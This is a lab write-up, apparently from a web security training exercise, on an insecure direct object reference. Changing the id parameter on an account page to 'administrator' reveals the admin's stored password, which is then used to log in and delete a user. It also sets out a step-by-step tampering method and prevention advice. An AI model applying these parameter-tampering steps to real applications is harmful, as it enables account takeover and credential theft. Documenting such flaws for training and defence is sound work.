## Lab Overview

**Vulnerability:** User ID Controlled by Request Parameter with Password Disclosure

**Category:** Horizontal Privilege Escalation / IDOR / Sensitive Data Exposure

---

# Goal

Obtain the administrator's password and use it to access the admin account, then delete **Carlos**.

---

# Recon

The application provided:

```text
Email: wiener@...
```

The account page was accessible through:

```http
GET /my-account?id=wiener
```

The page contained a password update feature:

```text
Current password
New password
Confirm password
```

The application exposed the current user's existing password.

---

# Testing

The `id` parameter controlled which user's account information was displayed.

Original request:

```http
GET /my-account?id=wiener
```

The value was modified to access another account.

First attempt:

```http
GET /my-account?id=admin
```

Response:

```http
302 Found
```

The request was redirected and did not expose the password.

---

# Exploitation

A different username was tested:

```http
GET /my-account?id=administrator
```

This time the response was:

```http
200 OK
```

The administrator account page was returned.

The page disclosed the administrator's existing password.

The password was then used to login as the administrator and access:

```http
GET /admin
```

The user **Carlos** was deleted successfully.

---

# Root Cause

The application trusted the user-controlled `id` parameter to identify the account being accessed.

It failed to verify whether the authenticated user was authorized to view another user's account information.

The vulnerable behavior:

```text
GET /my-account?id=administrator

↓

Return administrator data
```

---

# Vulnerability Flow

Normal:

```text
Wiener Session

↓

/my-account?id=wiener

↓

Wiener's Account
```

Attack:

```text
Wiener Session

↓

Change ID

↓

/my-account?id=administrator

↓

Administrator Account

↓

Password Disclosure
```

---

# Why It Worked

The application performed authentication:

```text
Is the user logged in?
```

But failed to perform authorization:

```text
Can this user access administrator's account?
```

Because the account identifier was controlled by the client, changing:

```text
wiener → administrator
```

revealed sensitive information.

---

# Testing Methodology

When testing account pages:

1. Identify account-related parameters:
    

```text
id
username
user
account
profile
```

2. Replace your username with another user:
    

Example:

```http
GET /my-account?id=wiener
```

↓

```http
GET /my-account?id=administrator
```

3. Check for sensitive information:
    

- Passwords
    
- API keys
    
- Email addresses
    
- Personal data
    
- Security settings
    

4. Pay attention to response differences:
    

- 200 OK
    
- 302 Redirect
    
- Different response lengths
    

---

# Impact

An attacker may be able to:

- Access administrator accounts.
    
- Obtain passwords.
    
- Take over accounts.
    
- Access restricted functionality.
    
- Fully compromise the application.
    

---

# Prevention

- Never allow users to select accounts through client-controlled parameters.
    
- Enforce object-level authorization.
    
- Never display existing passwords.
    
- Store passwords using secure hashing and never retrieve them.
    

---

# Key Takeaways

- IDOR can expose more than profile information; it can reveal credentials.
    
- Response codes can reveal whether an account exists.
    
- Test different usernames when access behavior changes.
    
- Existing passwords should never be stored or displayed by applications.